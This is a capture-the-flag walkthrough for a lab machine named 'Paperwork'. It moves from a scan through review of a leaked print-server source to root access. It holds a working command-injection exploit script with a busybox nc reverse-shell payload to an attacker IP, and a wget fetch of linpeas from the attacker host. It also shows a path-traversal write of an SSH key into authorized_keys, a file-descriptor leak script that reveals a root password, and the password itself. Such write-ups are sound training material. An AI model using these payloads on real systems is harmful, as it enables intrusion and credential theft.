# Paperwork - Easy

```sh
sudo vim /etc/hosts
# add paperwork.htb

nmap -T4 -p- -A -Pn -v paperwork.htb
# TCP scan

sudo nmap -sU -Pn -v paperwork.htb
# UDP scan
```

* open ports & services:

    * 22/tcp - ssh - OpenSSH 10.0p2 Ubuntu 5ubuntu5.4
    * 80/tcp - http - nginx 1.28.0
    * 1515/tcp - ifor-protocol?

* the webpage on port 80 is for 'Intranet | Document Archiving Service' for 'Corporate Systems: Department of Records & Archives'

* the webpage mentions that the backend spooler 'PRN-ARCHIVE-01' management console is offline, and the legacy gateway is active

* the portal seems to be used for printer work; it also mentions a valid identifier is required for remote jobs, for it to be processed through the legacy gateway

* there's an outgoing link for the internal processor to '/download/archive' - clicking on it downloads the 'paperwork-archive-v1.02.zip' file

* unzipping this zip file gives us a file 'server.py' - we can check its contents:

    ```py
    import socket
    import threading
    import subprocess
    import subprocess

    VALID_QUEUE = os.environ.get("LPD_QUEUE")

    class LpdHandler(threading.Thread):

        def __init__(self, sock, addr):
            super().__init__()
            self.sock = sock
            self.addr = addr
            self.id = f"[lpd-{addr[1]}]"

        def run(self):
            try:
                data = self.sock.recv(1024)
                if not data: return
                
                command = data[0]
                
                if command == 2:
                    self.handle_print_job(data)
                elif command in (3, 4):
                    self.sock.send(b"Archive_Printer is ready and printing.\n")
                    
            except Exception as e:
                print(f"{self.id} Error: {e}")
            finally:
                self.sock.close()

        def handle_print_job(self, data):
            queue = data[1:].decode().strip()
            
            if queue not in VALID_QUEUE:
                print(f"{self.id} Rejected: Invalid queue '{queue}'")
                self.sock.send(b'\x01') 
                return
            print(f"{self.id} Accepted job for queue: {queue}")
            while True:
                chunk = self.sock.recv(1024)
                if not chunk: break
                
                subcommand = chunk[0]
                self.sock.send(b'\x00') 
                    parts = chunk[1:].decode(errors='ignore').split()
                    if not parts: continue
                    
                    size = int(parts[0])
                    content = b""
                    while len(content) < size:
                        content += self.sock.recv(size - len(content) + 1)
                    
                    decoded_content = content.decode(errors='ignore')
                    
                    job_name = "Unknown"
                    for line in decoded_content.split('\n'):
                        line = line.strip()
                        if line.startswith('J'):
                            job_name = line[1:]
                            break
                    
                    print(f"{self.id} Executing archive for: {job_name}")
                    subprocess.Popen(f"echo 'Archive: {job_name}' >> /tmp/archive.log", shell=True)
                    
                    self.sock.send(b'\x00') 
                    self.sock.send(b'\x00')
                    while self.sock.recv(4096):
                        pass
                    break

    class LpdServer:

        def __init__(self, ip='0.0.0.0', port=1515):
            self.server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.server.bind((ip, port))
            self.server.listen(100)
            print(f"[*] LPD Server listening on {port}")

        def run(self):
            while True:
                sock, addr = self.server.accept()
                LpdHandler(sock, addr).start()

    if __name__ == "__main__":
        LpdServer(port=1515).run()
    ```

    * the script mentions LPD - this could be for the Line Printer Daemon (LPD) service, which runs on port 515 by default

    * [LPD](https://www.verylazytech.com/network-pentesting/line-printer-daemon-lpd-port-515) is a protocol used to manage print jobs on Linux; allows remote computers to submit print jobs to a central print server

    * from the script, we can see that the LPD server runs on port 1515 - this is the same service that's running on the target port 1515

    * from the 'run()' method, we can see that it accepts commands from user inputs

    * if the user inputs 3 or 4, it prints the message "Archive_Printer is ready and printing."

    * if the user inputs 2, the print job is handled - the given queue is validated with the env variable "LPD_QUEUE" - the job proceeds only if the queue is valid and matching

    * however, for this condition the script uses this logic - ```if queue not in VALID_QUEUE``` - the ```not in``` check is not the correct way to validate as using blank/null character can also return 'True'; so we can bypass this check

    * once the queue name validation is done, the next step is receiving data from client - an infinite loop is run for this

    * it extracts the first byte of data using ```subcommand = chunk[0]```, but does not do anything with this variable - so the first byte of each data line is not used anywhere

    * then, after removing the first byte, the remaining data is parsed as space-separated strings - here, the first element is extracted, converted to an integer, and fed to the 'size' variable

    * then, a loop continues till the length of content input reaches the 'size' variable value (i.e. - the first number from earlier input)

    * in this loop, it fetches data and adds to the 'content' variable

    * the contents of this variable are decoded and split by newline, and fed to the print job

    * the print job lines are separated if the line starts with 'J' (this prefix is used to indicate job name in standard LPD process)

    * once the line starting with 'J' is found, it breaks out of the loop, and logs the execution of archive

    * at the end, the script also writes the job name to '/tmp/archive.log' - however it uses ```shell=True``` for the subprocess command, which can be abused possibly -

        ```py
        subprocess.Popen(f"echo 'Archive: {job_name}' >> /tmp/archive.log", shell=True)
        ```
    
    * after this, it sends two null bytes and starts a new loop - to check for any other incomming data

* we can try interacting with the print service on port 1515 and test for any injection attacks:

    ```sh
    nc paperwork.htb 1515
    # it connects, but entering any data does not work
    ```

* we can connect to the service, but entering any data or input has no effect

* checking the 'server.py' script, we can see that it reads the command input in byte format - as seen from ```self.sock.recv(1024)```

* so we need to send inputs in raw bytes, similar to how it is mentioned in the script - we can use ```printf``` for this:

    ```sh
    printf '\x03' | nc paperwork.htb 1515

    printf '\x04' | nc paperwork.htb 1515
    # these inputs print the ready message
    ```

* so, for the job input, we need to input '\x02', followed by no characters - this is because the LPD queue name check is not being done correctly in the script

* however, after connecting to the service using ```nc```, it does not respond to any data the way we want to

* so, in order to test this correctly, we can use a script - this would be required to send the exact size and data in correct format

* in fact, we can test this locally - create a copy of the 'server.py' file for local testing (there would be some indentation errors that are to be corrected)

* run the local 'server.py' copy, and test with a custom script to connect to it and send sample job data - according to the requirements:

    ```py
    import socket

    HOST = "127.0.0.1"
    PORT = 1515

    JOB_NAME = "test"

    # establish TCP connection
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(5)
    sock.connect((HOST, PORT))
    print(f"Connected to {HOST}:{PORT}")

    # prepare sample data, and metadata
    sample_file = f"J{JOB_NAME}".encode()
    size = len(sample_file)
    metadata = f"\x02{size} sampledata\n".encode()

    # send initial command in bytes - 2
    queue = b'\x02\n'
    sock.sendall(queue)
    print(f"Sent queue request -> {queue}")

    # including socket receive - try and except loop
    # without receive, local test fails
    # set sample receive and breaking out of loop - we are not doing anything specific here
    while True:
        try:
            chunk = sock.recv(20)
        except socket.error:
            print("breaking out of loop")
            break

    # send metadata with job command included
    sock.sendall(metadata)
    print(f"Sent following data -> {metadata}")

    sock.sendall(sample_file)
    print(f"Sent following data -> {sample_file}")
    ```

* this works, and on the local system, we can see that the file ```/tmp/archive.log``` is created with the job name listed

* we can test further by modifying the 'JOB_NAME' variable with an injection payload:

    ```sh
    JOB_NAME = "test'; id; whoami; echo'"
    ```

* if we use this updated job name in the test script and run it, we can see that the ```id``` & ```whoami``` commands are executed (the output can be seen in the 'server.py' script running) - which means injection works

* we can modify the test script to run against the target machine now - include the payload for getting a reverse shell:

```py
import socket

HOST = "10.129.248.117"
PORT = 1515

JOB_NAME = "test'; busybox nc 10.10.14.49 6767 -e sh; echo'"

# establish TCP connection
sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.settimeout(5)
sock.connect((HOST, PORT))
print(f"Connected to {HOST}:{PORT}")

# prepare sample data, and metadata
sample_file = f"J{JOB_NAME}".encode()
size = len(sample_file)
metadata = f"\x02{size} sampledata\n".encode()

# send initial command in bytes - 2
queue = b'\x02\n'
sock.sendall(queue)
print(f"Sent queue request -> {queue}")

# including socket receive - try and except loop
# without receive, local test fails
# set sample receive and breaking out of loop - we are not doing anything specific here
while True:
    try:
        chunk = sock.recv(20)
    except socket.error:
        print("breaking out of loop")
        break

# send metadata with job command included
sock.sendall(metadata)
print(f"Sent following data -> {metadata}")

sock.sendall(sample_file)
print(f"Sent following data -> {sample_file}")
```

* setup a listener for the revshell and execute the exploit script:

    ```sh
    nc -nvlp 6767

    python3 exploit.py
    # this works
    ```

* the exploit script works and we get a reverse shell:

    ```sh
    id
    # 'lp' user

    # stabilise shell
    python3 -c 'import pty;pty.spawn("/bin/bash")'
    export TERM=xterm
    # Ctrl+Z
    stty raw -echo; fg
    # Enter twice

    pwd
    # '/opt/LPDserver'

    ls -la
    # this has the 'server.py' file

    cat server.py
    # same program

    cat /etc/passwd
    # we have one user 'archivist'

    ls -la /var

    ls -la /var/www
    # check web dir

    ls -la /var/www/html

    cat /var/www/html/index.nginx-debian.html
    # nothing interesting

    ls -la /opt

    ls -la /

    ls -la /home
    # 'archivist' folder, but we do not have read access
    ```

* we can use ```linpeas``` for basic enum - fetch script from attacker:

    ```sh
    cd /tmp

    wget http://10.10.14.49:8000/linpeas.sh

    chmod +x linpeas.sh && ./linpeas.sh
    ```

* findings from ```linpeas```:

    * box is running Linux version 6.17.0-40-generic, Ubuntu 25.10
    * user 'lp' is part of group 'lp' - not a standard user/group
    * multiple kernel exploits highlighted
    * running processes includes non-default programs:
        
        * ```/usr/bin/python3 /root/staging/CorpoSite/app.py``` - running as 'root'
        * ```/usr/bin/python3 /home/archivist/printer/jetdirect.py 9100 /home/archivist/printer/ /home/archivist/printer/logs/commands.log``` - running as 'archivist'
        * ```/usr/bin/python3 /opt/LPDServer/server.py``` - running as 'lp'
        * ```/usr/bin/python3 /usr/bin/paperwork-daemon``` - running as 'root'
    
    * 'corposite.service' & 'paperwork.service' services highlighted as non-default service running as 'root'
    * local-only listeners running on multiple ports - 323, 1337, 9100
    * 'paperwork.htb' webpage running via proxy on localhost port 1337

* first, we can check if we can access any of the programs run by 'archivist' user:

    ```sh
    ls -la /home/archivist/printer

    ls -la /home/archivist/printer/logs

    cat /home/archivist/printer/jetdirect.py

    cat /home/archivist/printer/logs/commands.log
    # we get permission denied errors
    ```

* we are unable to check any of the programs in 'archivist' home dir

* as we know that it is running the 'jetdirect.py' script over port 9100, we can try looking into it

* Googling for services associated with port 9100 leads to [PJL - Printer Job Language](https://www.verylazytech.com/pjl-printer-job-language-port-9100)

* we can use the PJL enumeration commands to communicate with the printer program:

    ```sh
    which nc
    # nc is not installed

    which socat
    # '/usr/bin/socat'

    # instead of nc, we can use socat for connections

    # fetch device id
    echo -e "@PJL INFO ID\r\n" | socat - TCP:localhost:9100,shut-down
    # '-' to read input from stdin
    # 'shut-down' for shutting down after sending input - optional

    # this works, and we get printer ID - 'HP LASERJET 4ML'

    # we can connect directly to the service as well
    socat - TCP:localhost:9100

    # we are connected
    @PJL INFO ID

    # status
    @PJL INFO STATUS
    # 'OK'

    # env variables
    @PJL INFO VARIABLES
    # 'OK'

    # product info
    @PJL INFO PRODINFO
    # 'OK'

    # file system info
    @PJL INFO FILESYS
    # shows volume '0:'

    # timeout settings
    @PJL INFO TIMEOUT

    # memory info
    @PJL INFO MEMORY

    # config details
    @PJL INFO CONFIG

    # page description languages
    @PJL INFO PAGEPROTECT

    # Ustatus variables
    @PJL INFO USTATUS

    # device capabilities
    @PJL INFO USTATUS DEVICE
    ```

* checking the printer device info and config details does not give us much data

* we can check further by running the filesystem enumeration commands:

    ```sh
    # list root directory
    @PJL FSDIRLIST NAME="0:\" ENTRY=1 COUNT=65535
    # mentions file 'jetdirect.py' and directory 'logs'
    # we are in the '/home/archivist/printer' directory

    # check 'logs' directory
    @PJL FSDIRLIST NAME="0:\logs" ENTRY=1 COUNT=100
    # we have 'commands.log' here
    
    # download 'jetdirect.py' file, using mentioned size in above output
    @PJL FSUPLOAD NAME="0:\jetdirect.py" OFFSET=0 SIZE=5119
    # this prints the 'jetdirect.py' file

    # similarly, download the log file
    @PJL FSUPLOAD NAME="0:\logs\commands.log" OFFSET=0 SIZE=1129
    ```

* the contents of 'jetdirect.py' shows that it supports download & upload of files, and also logs all commands ran to the 'commands.log' file - but does not disclose any secrets:

    ```py
    #!/usr/bin/env python3

    import os
    import sys
    import socket
    import logging
    import re
    import hashlib

    class PJLServer:
        def __init__(self):
            self._server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self._server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)

        def listen(self, port=9100, backlog=100):
            self._server.bind(("127.0.0.1", port))
            self._server.listen(backlog)
            logging.info("Listening on port %d" % port)

        def accept(self):
            client, addr = self._server.accept()
            logging.info("[%s] connected" % addr[0])
            return PJLClient(client, addr[0])

    class PJLClient:
        def __init__(self, client, address):
            self._client = client
            self._address = address

        def get_line(self):
            """Reads until a newline to get a single PJL command."""
            line = b""
            while True:
                char = self._client.recv(1)
                if not char: return None
                line += char
                if char == b"\n": break
            return line

        def reply(self, message):
            if isinstance(message, str):
                message = message.encode("utf-8")
            self._client.sendall(message)

        def close(self):
            self._client.close()

    class Filesystem:
        def __init__(self, root_dir):
            self._root = os.path.abspath(root_dir)

        def _translate(self, path):
            clean = path.replace("0:", "").replace("\\", "/").lstrip("/")
            return os.path.normpath(os.path.join(self._root, clean))

        def listdir(self, name=""):
            target = self._translate(name)
            if not os.path.exists(target): return "FILEERROR=1"
            try:
                items = os.listdir(target)
                res = [". TYPE=DIR", ".. TYPE=DIR"]
                for i in items:
                    p = os.path.join(target, i)
                    res.append(f"{i} TYPE={'DIR' if os.path.isdir(p) else 'FILE'} SIZE={os.path.getsize(p)}")
                return "\n".join(res)
            except: return "FILEERROR=1"

        def read(self, path):
            target = self._translate(path)
            if os.path.isfile(target):
                with open(target, "rb") as f: return f.read()
            return None

        def write(self, path, data):
            target = self._translate(path)
            try:
                os.makedirs(os.path.dirname(target), exist_ok=True)
                with open(target, "wb") as f: f.write(data)
                return "OK"
            except: return "FILEERROR=1"

    fs = None

    def handle_download(command, client):
        m = re.search(r'NAME\s*=\s*"([^"]+)"\s*SIZE\s*=\s*(\d+)', command, re.I)
        if not m: return "FILEERROR=1"
        path, size = m.group(1), int(m.group(2))
        
        logging.info(f"Receiving file: {path} ({size} bytes)")
        data = b""
        while len(data) < size:
            chunk = client._client.recv(min(size - len(data), 4096))
            if not chunk: break
            data += chunk
        return fs.write(path, data)

    def handle_upload(command):
        m = re.search(r'NAME\s*=\s*"([^"]+)"', command, re.I)
        if not m: return "FILEERROR=1"
        path = m.group(1)
        data = fs.read(path)
        if data is None: return "FILEERROR=1"
        header = f'@PJL FSUPLOAD NAME="{path}" SIZE={len(data)}\n'.encode("utf-8")
        return header + data

    if __name__ == "__main__":
        if len(sys.argv) < 3:
            print(f"Usage: {sys.argv[0]} <PORT> <ROOT_DIR>")
            sys.exit(1)

        fs = Filesystem(sys.argv[2])
        LOG_FILE = "/home/archivist/printer/logs/commands.log"
        logging.basicConfig(
            level=logging.INFO,
            format="%(message)s",
            handlers=[
                logging.FileHandler(LOG_FILE),
                logging.StreamHandler(sys.stdout)
            ]
        )
        server = PJLServer()
        server.listen(int(sys.argv[1]))

        while True:
            client = server.accept()
            while True:
                line_bytes = client.get_line()
                if not line_bytes: break
                
                # Filter protocol noise
                if b"@" not in line_bytes: continue
                line = line_bytes[line_bytes.find(b"@"):].decode("utf-8", errors="ignore").strip()
                
                if not line.startswith("@PJL"): continue
                logging.info(f"Command: {line}")

                if "FSDOWNLOAD" in line.upper():
                    res = handle_download(line, client)
                    client.reply(res + "\r\n")
                elif "FSUPLOAD" in line.upper():
                    res = handle_upload(line)
                    client.reply(res)
                elif "FSDIRLIST" in line.upper() or "FSQUERY" in line.upper():
                    m = re.search(r'NAME\s*=\s*"([^"]+)"', line, re.I)
                    res = fs.listdir(m.group(1) if m else "0:/")
                    client.reply(res + "\r\n")
                elif "INFO ID" in line.upper():
                    client.reply("HP LASERJET 4ML\r\n")
                elif "INFO FILESYS" in line.upper():
                    client.reply("VOLUME TOTAL SIZE FREE SPACE LOCATION LABEL STATUS\n0:     1755136    1718272    <HT>     <HT>  READ-WRITE\r\n")
                elif "ECHO" in line.upper():
                    client.reply(line + "\r\n")
                else:
                    client.reply("OK\r\n")
            client.close()
    ```

    * the script simulates the HP PJL server over TCP 9100 - with which we can interact using PJL commands

    * most of the functionality seems to be standard functionality - listing files, uploading & downloading files, and fetching information

    * however, as it is a custom script, there are some issues/vulnerabilities in the script which can be checked further

    * specifically, in the 'Filesystem' class, the PJL paths are translated to the paths on the target machine

    * the '_translate' method removes the volume indicator '0:', replaces backslashes by a forward slash, and removes '/' character - then it joins it to the root dir (parent folder), and ```os.path.normpath``` removes the '.' and '..' components:

        ```py
        clean = path.replace("0:", "").replace("\\", "/").lstrip("/")
        return os.path.normpath(os.path.join(self._root, clean))
        ```
    
    * the problem in this method is that there are no checks for ensuring the resulting path is within the same root directory structure

    * for example, if the root directory in this case is ```/home/archivist/printer``` (which we know from the process info as well as file listing), if we provide an input path such as ```0:\\..\\..\\..\\etc\\passwd``` - the function translates this to ```/etc/passwd``` (we can confirm this by testing the function locally)

    * similarly, if we were to input the path ```0:\\..\\..\\..\\home\\archivist\\.ssh\\id_rsa```, the function translates this to ```/home/archivist/.ssh/id_rsa```

    * so if the path input can be injected correctly, we can use it to write to SSH keys and get access as 'archivist'

    * additionally, this vulnerable '_translate' method is used in other methods as well - including 'listdir', 'read' & 'write' methods - which means the exploit carries over to those functions

* we can test if the path injection vulnerability works by using the PJL commands:

    ```sh
    socat - TCP:localhost:9100
    # connect again to PJL program in case connection got timed out

    @PJL FSDIRLIST NAME="0:\\..\\..\\..\\home\\archivist" ENTRY=1 COUNT=100
    # this works, and we get the listing for '/home/archivist'
    # we have '.ssh' directory here

    @PJL FSDIRLIST NAME="0:\\..\\..\\..\\home\\archivist\\.ssh" ENTRY=1 COUNT=100
    # the '.ssh' folder includes an empty 'authorized_keys' file
    ```

* as the path abuse seems to work, we can exploit this by writing to the public SSH key file at ```/home/archivist/.ssh/authorized_keys```:

    ```sh
    # on attacker

    ssh-keygen -f archivist
    # creates key pair
    # we can use passphrase 'archivist'

    chmod 600 archivist

    cat archivist.pub
    # copy public key file contents
    ```

    ```sh
    # in reverse shell
    # write the public key file content to the 'authorized_keys' file
    # using the path traversal vuln

    @PJL FSDOWNLOAD FORMAT:BINARY NAME="0:\\..\\..\\..\\home\\archivist\\.ssh\\authorized_keys" SIZE=125\r\n
    ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGO4AeSklvmMjMR+igY9+xUJzyPZTY62b5GhvmrUH1GZ svheartvsnares@htb-lcmqy6lnte-htb-cloud-com
    
    # file content to be entered in separate line, immediately after the 'FSDOWNLOAD' command
    # get exact size from 'ls -la' listing
    # '\r\n' operators are required, as without this we get 'FILEERROR=1'

    # check if file was written correctly

    @PJL FSDIRLIST NAME="0:\\..\\..\\..\\home\\archivist\\.ssh" ENTRY=1 COUNT=100
    # file size is updated

    @PJL FSUPLOAD NAME="0:\\..\\..\\..\\home\\archivist\\.ssh\\authorized_keys" OFFSET=0 SIZE=125
    ```

    ```sh
    # on attacker
    # try SSHing now

    ssh -i archivist archivist@paperwork.htb
    # this works with passphrase 'archivist'
    ```

* we have SSH access as user now:

    ```sh
    sudo -l
    # sudo not installed

    ls -la

    cat user.txt
    # user flag
    ```

* we can try further enumeration using ```linpeas.sh``` again:

    ```sh
    wget http://10.10.14.49:8000/linpeas.sh

    chmod +x linpeas.sh && ./linpeas.sh
    ```

* findings from ```linpeas```:

    * non-default process ```/usr/bin/python3 /usr/bin/paperwork-daemon``` running as 'root'
    * non-default service files mentioned - including 'corposite.service', 'jetdirect.service', 'paperwork.service'

* we can check the paperwork process first, as it is being run by 'root' and could be a privesc vector:

    ```sh
    ls -la /usr/bin/paperwork-daemon
    # read-only access

    cat /usr/bin/paperwork-daemon
    ```

    ```py
    #!/usr/bin/python3
    import socket, os, array, hashlib
    import zipfile
    import shutil

    try:
        admin_fd = os.open("/etc/paperwork/admin_pins.conf", os.O_RDONLY)
    except Exception:
        os._exit(1)

    LOG_PATH = "/home/archivist/printer/logs/commands.log"

    def get_admin_secret():
        data = os.pread(admin_fd, 1024, 0).decode().strip()
        if "ADMIN_PASSWORD=" in data:
            return data.split("ADMIN_PASSWORD=")[1].split("\n")[0]
        return data

    def scan_for_malice():
        if not os.path.exists(LOG_PATH):
            return False
        with open(LOG_PATH, 'r') as f:
            content = f.read().upper()
            if any(trigger in content for trigger in ["FSQUERY", "FSUPLOAD", "FSDOWNLOAD"]):
                return True
        return False

    def trigger_lockdown(conn):
        try:
            log_fd = os.open(LOG_PATH, os.O_RDONLY)
            evidence_bundle = array.array("i", [log_fd, admin_fd])
            msg = b"ALERT: SECURITY_VIOLATION. FORENSIC_CONTEXT_ATTACHED."
            conn.sendmsg([msg], [(socket.SOL_SOCKET, socket.SCM_RIGHTS, evidence_bundle)])

            zip_path = "/root/quarantine/evidence.zip"
            with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
                zipf.write(LOG_PATH, arcname="commands.log")


            with open(LOG_PATH, 'w') as f:
                f.truncate(0)

            os.close(log_fd)
        except:
            pass

    def main():
        socket_path = "/run/paperwork/mgmt.sock"
        if os.path.exists(socket_path): os.remove(socket_path)
        if not os.path.exists("/run/paperwork"): os.makedirs("/run/paperwork")

        s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        s.bind(socket_path)
        os.chmod(socket_path, 0o660)
        os.chown(socket_path, 0, 1000) 
        s.listen(5)

        while True:
            conn, _ = s.accept()
            
            if scan_for_malice():
                trigger_lockdown(conn)
            else:
                secret = get_admin_secret()
                token = hashlib.sha256(f"SYSTEM_CLEAN:{secret}".encode()).hexdigest()
                conn.sendall(f"STATUS: SYSTEM_CLEAN\nSIGNATURE: {token}\n".encode())
                
            conn.close()

    if __name__ == "__main__":
        main()
    ```

    * the script listens on a socket path at ```/run/paperwork/mgmt.sock```

    * the folder ```/run/paperwork``` is created for it - and it has access for 'root' only

    * the script is used for monitoring for any malicious commands - if no malicious commands are found, an encoded string is printed on the socket connection

    * if any suspicious commands are found, a lockdown sequence is initiated, in which a ZIP file is created and passed on the socket connection

    * there is also a file defined at ```/etc/paperwork/admin_pins.conf```, but this can be read only by 'root'

    * the file is read using ```os.open()```, and the file descriptor is stored in 'admin_fd' variable

    * the 'get_admin_secret()' function fetches the admin password value from the above file descriptor - this is the password that is encoded in SHA256 and returned in the main function (if nothing malicious is found)

    * the 'scan_for_malice()' function checks firstly if the logging path at ```/home/archivist/printer/logs/commands.log``` exists or not - if it does not exist it returns False

    * if the logging path exists, it reads the file content and checks for triggers using keywords - "FSQUERY", "FSUPLOAD", "FSDOWNLOAD" - if any triggers are found, the function returns True; else it returns False

    * the 'trigger_lockdown()' function is executed when any malicious activity is detected

    * this function opens the log file and keeps in file descriptor 'log_fd', and creates an array for 'log_fd' and 'admin_fd' files

    * then, an alert message is sent over the socket connection with socket capabilities ```SOL_SOCKET``` & ```SCM_RIGHTS```:

        ```py
        conn.sendmsg([msg], [(socket.SOL_SOCKET, socket.SCM_RIGHTS, evidence_bundle)])
        ```
    
    * ```SCM_RIGHTS``` is used to send file descriptors between processes

    * then, a ZIP file is created at ```/root/quarantine/evidence.zip```, and the command log contents are written and compressed to this ZIP file

    * then, it opens the command log file at ```/home/archivist/printer/logs/commands.log``` and sets its size to 0, and closes the file descriptor using ```os.close(log_fd)```

    * however, the 'admin_fd' file descriptor is never closed - this can be checked further

* from the script, when a trigger is detected, the 'trigger_lockdown()' function is called, which passes both file descriptors 'log_fd' & 'admin_fd' to the connected client using ```SCM_RIGHTS```

* we can try inspecting the 'admin_fd' descriptor - we can create a script for the socket connection & read (used AI for this):

    ```py
    import os, socket, array

    socket_path = "/run/paperwork/mgmt.sock"

    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.connect(socket_path)
    # connect to the same socket path

    # receive the message and ancillary file descriptors using recvmsg - opposite of sendmsg
    fds = array.array("i")

    message, ancillary, flags, address = s.recvmsg(1024,socket.CMSG_SPACE(2 * fds.itemsize))
    print(f"Server response -> {message.decode(errors="replace")}")

    # then, extract received fds

    for level, ctype, data in ancillary:
        if level == socket.SOL_SOCKET and ctype == socket.SCM_RIGHTS:
            received_fds = array.array("i")
            received_fds.frombytes(data[:len(data) - (len(data) % received_fds.itemsize)])
            fds.extend(received_fds)

    print(f"Received descriptors -> {list(fds)}")

    # finally, read received files

    for index, fd in enumerate(fds):
        print(f"\n Descriptor {index} -> FD -> {fd}")
        os.lseek(fd, 0, os.SEEK_SET)
        contents = os.read(fd, 4096)
        print(f"\n Contents -> {contents.decode(errors="replace")}")
        os.close(fd)

    s.close()
    ```

* for this to work, we need to ensure the 'commands.log' file exists and has trigger words included

* if it is empty, we can run any of the 'FSUPLOAD' PJL commands from earlier to trigger the required sequence

* then, we can run the exploit script:

    ```sh
    python3 exploit.py
    # this works
    ```

* the exploit script works and the file descriptor contents reveal the admin password 'ApparelMortuaryCedar22'

* we can use this to check login as root:

    ```sh
    su root
    # the password works, we have root

    ls -la /root

    cat /root/root.txt
    # root flag
    ```
